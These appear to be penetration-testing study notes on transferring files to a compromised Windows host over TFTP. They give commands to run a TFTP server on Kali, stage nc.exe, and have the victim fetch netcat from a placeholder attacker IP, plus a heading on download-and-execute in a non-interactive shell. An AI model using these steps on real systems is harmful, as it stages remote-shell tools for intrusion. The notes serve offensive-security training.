## Goals
* Pre-installed: Up to WinXP, 2003 
* Need to install: Win7 and 2008 and above
* UDP port 69.

In attacker, to install TFTP server in Kali
* mkdir /tftp
* atftpd --daemon --port 69 /tftp
* cp /usr/share/windows-binaries/nc.exe /tftp/

In victim, to get files from attacker 
* tftp -i Attacker_ip get nc.exe

## Copy and paste to non-interactive remote shell
* To copy content of the above file in a non-interactive remote shell 
* To execute and download a file